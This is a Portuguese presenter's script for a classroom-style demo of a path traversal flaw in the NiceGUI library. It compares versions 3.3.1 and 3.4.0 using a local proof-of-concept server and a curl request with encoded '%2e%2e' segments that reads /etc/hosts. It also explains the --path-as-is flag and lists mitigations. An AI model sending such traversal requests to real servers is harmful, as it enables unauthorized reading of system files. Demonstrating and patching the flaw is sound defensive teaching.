Rodar os seguintes comandos para ativar o pyenv:

```
python -m venv venv-antes
source venv-antes/bin/activate
pip install nicegui==3.3.1
pip show nicegui # mostrar a versão
deactivate

python -m venv venv-depois
source venv-depois/bin/activate
pip install nicegui==3.4.0
pip show nicegui # mostrar a versão
deactivate
```

Para mostrar o exemplo:

```
source venv-antes/bin/activate
python3 exemplo/main.py
# acessar em http://localhost:8080
```

1. Requisitos

- Ter pelo menos das duas versões acima da lib instaladas no computador, e estar em uma delas para fazer a primeira demonstração. 
- Ter `curl`

2. Apresentar o que o NiceGUI 
Para mostrar o quão simples é, pode mostrar o código em /exemplo/main.py

Para rodar: 

```
python3 exemplo/main.py
```

Ou abre automaticamente ou você mesmo acessa http://localhost:8080 para mostrar

3. Demonstração de como a função de ler arquivo funciona - tanto faz a versão da lib aqui

´´´
python3 vulnerabilidade/poc.py
curl --path-as-is -v "http://localhost:8080/media/exemplo.txt"
cat vunerabilidade/media/exemplo.txt # Ou mostrar pela IDE mesmo
´´´

4. Mostrar a vulnerabilidade

- '%2e%2e' com a decodificação do `curl` fica '..' (comando de voltar no diretório)
- Precisa usar a flag `--path-as-is` nesse caso pq se não o próprio `curl` (nas versões mais recentes) normaliza esse '%2e%2e' para resolver path traversal
- a flag `-v` é de verbose. Vamos usa-lá para conseguir ver certinho os códigos de respostas HTTP

´´´
source venv-antes/bin/activate
pip show nicegui
python3 vulnerabilidade/poc.py
curl --path-as-is -v "http://localhost:8080/media/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/hosts" # Ajustar o caminho caso precise
curl --path-as-is -v "http://localhost:8080/media/exemplo.txt"
´´´ 

Aí mostra o pacote no wireshark. Dá pra filtrar por source, porta e etc.

5. Workaround

Antes da saída do patch oficial na versão 3.4.0, uma equipe que precisasse manter o sistema no ar poderia aplicar três camadas de mitigação paliativa:

Primeiro, na camada de rede, colocando um WAF (web application firewall) ou um proxy reverso como o Nginx na frente da aplicação Python para filtrar e bloquear na borda qualquer URL contendo sequências de retorno de diretório, como `..` ou `%2e%2e`, antes que a requisição chegue ao código vulnerável.

Segundo, aplicando isolamento e o princípio do menor privilégio, rodando a aplicação dentro de um contêiner Docker com um usuário dedicado que tenha permissão de leitura apenas na pasta de mídia. Assim, mesmo que um atacante explore a falha, ele fica preso ao contêiner e não consegue acessar arquivos sensíveis do sistema hospedeiro.

Por fim, como contorno direto na aplicação, seria possível evitar o uso do `add_media_files()` e delegar o envio desses arquivos estáticos diretamente ao Nginx, ou então criar uma rota própria validando e normalizando o caminho antes de abrir o arquivo.

6. Mostrar como fica depois da solução do patch

´´´
source venv-depois/bin/activate
pip show nicegui
python3 vulnerabilidade/poc.py
curl --path-as-is -v "http://localhost:8080/media/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/hosts" # Ajustar o caminho caso precise
´´´ 